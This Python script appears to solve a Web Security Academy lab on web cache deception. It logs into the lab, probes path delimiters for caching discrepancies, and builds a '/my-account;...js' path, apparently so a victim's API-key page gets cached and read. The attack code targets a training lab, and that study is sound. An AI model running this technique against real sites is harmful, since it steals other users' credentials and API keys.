from html.parser import HTMLParser
import random
import re
import sys
import time
import requests
from rich.console import Console
from rich.markup import escape
from rich.panel import Panel
from rich.rule import Rule

from LAB_selenium import main as start_selenium

console = Console()
session = requests.Session()

TEST = True

class CsrfTokenParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.token = None

    def handle_starttag(self, tag, attrs):
        if tag.lower() == "input":
            attributes = dict(attrs)
            if attributes.get("name") == "csrf":
                self.token = attributes.get("value")

def get_csrf_token(html):
    parser = CsrfTokenParser()
    parser.feed(html)
    return parser.token

class DivTextParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.div_stack = []
        self.found = False
        self.matching_divs = []

    def handle_starttag(self, tag, attrs):
        if tag.lower() == "div":
            self.div_stack.append([])

    def handle_data(self, data):
        for content in self.div_stack:
            content.append(data)

    def handle_endtag(self, tag):
        if tag.lower() == "div" and self.div_stack:
            content = "".join(self.div_stack.pop())
            if "your api key" in content.casefold():
                self.found = True
                self.matching_divs.append(content)

def has_api_key_div(html):
    parser = DivTextParser()
    parser.feed(html)
    return parser.found or any(
        "your api key" in "".join(content).casefold()
        for content in parser.div_stack
    )

def get_api_key_values(html):
    parser = DivTextParser()
    parser.feed(html)
    div_contents = parser.matching_divs + [
        "".join(content)
        for content in parser.div_stack
        if "your api key" in "".join(content).casefold()
    ]
    values = []
    for content in div_contents:
        match = re.search(
            r"your\s+api\s+key\s+is\s*:\s*(.+)",
            content,
            flags=re.IGNORECASE,
        )
        if match:
            value = match.group(1).strip()
            if value and value not in values:
                values.append(value)
    return values

def print_step(title, detail):
    console.print()
    console.print(Rule(title, style="cyan"))
    console.print(detail)

def print_status(label, response):
    style = "green" if response.status_code < 400 else "red"
    console.print(f"  {label:<22} [bold {style}]HTTP {response.status_code}[/]")
    for header in ("X-Cache", "Cache-Control"):
        value = response.headers.get(header)
        display_value = escape(value) if value is not None else "[dim]not present[/]"
        console.print(f"  {header:<22} {display_value}")

def get_max_age(response):
    for directive in response.headers.get("Cache-Control", "").split(","):
        name, separator, value = directive.strip().partition("=")
        if name.casefold() == "max-age" and separator:
            value = value.strip().strip('"')
            if value.isdigit():
                return int(value)
    return None

def print_api_key_div(label, response):
    api_keys = get_api_key_values(response.text)
    found = has_api_key_div(response.text)
    result = "[bold green]FOUND[/]" if found else "[bold red]NOT FOUND[/]"
    console.print(f"  {label:<22} Matching API-key <div>: {result}")
    for api_key in api_keys:
        console.print(f"  {'API key':<22} [bold]{escape(api_key)}[/]")
    max_age = get_max_age(response)
    console.print(f"  {'Max Age':<22} {max_age}")
    if found:
        time.sleep(1)  # Pause for a second to allow the user to read the output

def print_response_diff(first, second):
    print_step("RESPONSE COMPARISON", "First response versus retry")
    if first.status_code != second.status_code:
        console.print(f"  Status: {first.status_code} -> {second.status_code}")

    first_headers = {name.lower(): (name, value) for name, value in first.headers.items()}
    second_headers = {name.lower(): (name, value) for name, value in second.headers.items()}
    sensitive_headers = {
        "set-cookie",
        "authorization",
        "proxy-authorization",
        "www-authenticate",
    }
    for name in sorted(first_headers.keys() | second_headers.keys()):
        old_name, old_value = first_headers.get(name, (name, None))
        new_name, new_value = second_headers.get(name, (name, None))
        if old_value == new_value:
            continue
        label = new_name or old_name
        if name in sensitive_headers:
            old_value = "[redacted]" if old_value is not None else "[absent]"
            new_value = "[redacted]" if new_value is not None else "[absent]"
        else:
            old_value = escape(old_value) if old_value is not None else "[absent]"
            new_value = escape(new_value) if new_value is not None else "[absent]"
        console.print(f"  {label}: {old_value} -> {new_value}")

    if first.content != second.content:
        console.print(
            f"  Body: changed ({len(first.content)} -> {len(second.content)} bytes)"
        )
    else:
        console.print("  Body: unchanged")

def get_with_cache_retry(
    session: requests.Session,
    url: str,
    label: str,
    allow_redirects: bool = False,
    retry_on_miss: bool = True,
    show_api_key: bool = False,
):
    response = session.get(
        url,
        timeout=15,
        allow_redirects=allow_redirects,
    )
    print_status(label, response)
    if show_api_key:
        print_api_key_div(f"{label} first response", response)

    if retry_on_miss and response.headers.get("X-Cache", "").strip().casefold() == "miss":
        print_step("CACHE RETRY - to check if becomes a hit", f"X-Cache is present and is miss; repeating GET {url}")
        retry = session.get(
            url,
            timeout=15,
            allow_redirects=allow_redirects,
        )
        print_status(f"{label} retry", retry)
        if show_api_key:
            print_api_key_div(f"{label} retry response", retry)
        print_response_diff(response, retry)
        return retry

    if show_api_key:
        print_api_key_div(label, response)
    return response


def main():
    lab_id = sys.argv[1].strip()
    if not re.fullmatch(r"[a-zA-Z0-9-]+", lab_id):
        print("LAB_ID must contain only letters, numbers, and hyphens.")
        return 1

    base_url = f"https://{lab_id}.web-security-academy.net"


    if TEST:    # esegue l'intero discovery della vulnerabilità
        working_paths = []
        working_delimiters = []
        
        print_step("INITIAL REQUEST", f"GET {base_url}/")
        response = get_with_cache_retry(
            session,
            base_url + "/",
            "Home page",
            retry_on_miss=False,
        )

        time.sleep(1)

        if response.status_code != 200:
            print_step("STOP", f"Initial request to {base_url}/ returned HTTP {response.status_code}. EXITING...")
            sys.exit(1)

        print_step("BEFORE LOGIN", f"GET {base_url}/my-account")
        response = get_with_cache_retry(
            session,
            base_url + "/my-account",
            "Account before login",
            retry_on_miss=False,
        )
        console.print(f"  {'Redirect':<22} {response.headers.get('Location', 'none')}")

        time.sleep(1)

        print_step("LOGIN PAGE", f"GET {base_url}/login")
        login_page = get_with_cache_retry(
            session,
            base_url + "/login",
            "Login page",
            allow_redirects=True,
            retry_on_miss=False,
        )

        time.sleep(1)

        if login_page.status_code >= 400:
            print_step("LOGIN ERROR", "Could not load the login form.")
            console.print(login_page.text[:1000], markup=False)
            sys.exit(1)

        csrf_token = get_csrf_token(login_page.text)
        if not csrf_token:
            print_step("LOGIN ERROR", "No CSRF token was found in the login form.")
            sys.exit(1)

        payload = {
            "username": "wiener",
            "password": "peter",
            "csrf": csrf_token,
        }

        response = session.post(
            base_url + "/login",
            data=payload,
            timeout=15,
            allow_redirects=False,
        )

        time.sleep(1)

        print_step("LOGIN", f"POST {base_url}/login")
        print_status("Login", response)
        console.print(f"  {'Redirect':<22} {response.headers.get('Location', 'none')}")

        if response.status_code >= 400:
            print_step("LOGIN ERROR", "Server response body (first 1000 characters):")
            console.print(response.text[:1000], markup=False)
            sys.exit(1)

        path_without_segment = "/my-account/"
        url_without_segment = base_url + path_without_segment
        response = get_with_cache_retry(
            session,
            url_without_segment,
            "GET /my-account",
            retry_on_miss=False,
        )

        time.sleep(1)

        if response.status_code != 200:
            print_step("STOP", f"Account page redirected to {response.headers.get('Location', 'unknown')}.")
            sys.exit(1)

        print_step("AUTHENTICATED ACCOUNT", f"GET {url_without_segment}")
        print_api_key_div("GET /my-account", response)

        path_without_extension = path_without_segment + "abc"
        url_without_extension = base_url + path_without_extension
        print_step("ADDING NON-EXISTENT SEGMENT", f"GET {url_without_extension}")
        response = get_with_cache_retry(
            session,
            url_without_extension,
            path_without_extension,
            retry_on_miss=False,
        )
        print_api_key_div(path_without_extension, response)

        time.sleep(1)

        if response.status_code != 404:
            print_step("STOP", f"Request to {url_without_extension} returned HTTP {response.status_code}. EXITING...")
            sys.exit(1)

        path_without_extension = path_without_extension.replace("/abc", "abc")
        url_without_extension = base_url + path_without_extension
        print_step("CHANGING NON-EXISTENT SEGMENT - REMOVED '/'", f"GET {url_without_extension}")
        response = get_with_cache_retry(
            session,
            url_without_extension,
            path_without_extension,
            retry_on_miss=False,
        )
        print_api_key_div(path_without_extension, response)

        time.sleep(1)

        if response.status_code != 404:
            print_step("STOP", f"Request to {url_without_extension} returned HTTP {response.status_code}. EXITING...")
            sys.exit(1)

        delimiters = ['!','"','#','$','%','&',"'",'(',')','*','+',',','-','.',':',';','<','=','>','?','@','[','\\',']','^','_','`','{','|','}','~','%21','%22','%23','%24','%25','%26','%27','%28','%29','%2A','%2B','%2C','%2D',f'%2E',f'%2F','%3A','%3B','%3C','%3D',f'%3E',f'%3F','%40','%5B','%5C','%5D',f'%5E',f'%5F','%60','%7B','%7C','%7D',f'%7E']
        used_delimiters = []
        for _ in range(0, len(delimiters)):
            def change_delimiter(path_without_segment):
                '''change the delimiter of the last segment of the path to another one from the list of delimiters'''
                if len(used_delimiters) == len(delimiters):
                    console.print(" [bold red]Tutti i delimitatori sono stati testati, ma nessuno ha funzionato. Esco.[/bold]")
                    if len(working_delimiters)==0:
                        console.print(" [bold red]Nessun delimitatore ha funzionato. Esco.[/bold]")
                        sys.exit(1)
                    return ""
                new_delimiter = random.choice(delimiters)
                while new_delimiter in used_delimiters:
                    new_delimiter = random.choice(delimiters)

                used_delimiters.append(new_delimiter)
                path_without_segment = path_without_segment[:-1] + new_delimiter

                return path_without_segment+"abc"

            path_without_extension = change_delimiter(path_without_segment)
            url_without_extension = base_url + path_without_extension
            print_step(F"CHANGING NON-EXISTENT SEGMENT - USING DELIMITER {used_delimiters[-1]}", f"GET {url_without_extension}")
            console.print(f"  Current path: {path_without_extension}")

            response = get_with_cache_retry(
                session,
                url_without_extension,
                path_without_extension,
                retry_on_miss=False,
            )
            print_api_key_div(path_without_extension, response)


            if response.status_code == 200:
                console.print(" [bold]trovato un delimiter che funziona![/bold]")
                working_paths.append(path_without_extension.split('/')[-1])
                working_delimiters.append(used_delimiters[-1])
                console.print(f"  [bold]Working paths: {working_paths}[/bold]")
                console.print(f"  [bold]Working delimiters: {working_delimiters}[/bold]")

            time.sleep(1)

        console.print(f"\n\n [bold] Discovered working paths: {working_paths}")
        console.print(f"\n [bold] and working delimiters: {working_delimiters}")

    # generate a new uuid for the next request to avoid hitting the cache again
    uuid = str(int(time.time() * 1000))
    random_index = random.randint(0, len(working_delimiters) - 1)
    console.print(f" \n [bold] We are going to use working delimiter: {working_delimiters[random_index]} and path: {working_paths[random_index]}\n")
    # caching_path = "/my-account" + (working_delimiters[random_index] if TEST else ";") + "carlito" + uuid + ".js"
    caching_path = "/my-account" + ";" + "carlito" + uuid + ".js"       # hardcode the delimiter to ";" a quanto pare l'unico che funziona
    page_to_be_cached = base_url + caching_path
    if start_selenium(2, lab_id=lab_id, uuid=uuid, page_to_be_cached=page_to_be_cached, exploit=True)==1:
        if start_selenium(2, lab_id=lab_id, page_to_be_cached=page_to_be_cached, exploit=False)==1:
            console.print(" [bold green]Risolto!")

if __name__ == "__main__":
    sys.exit(main())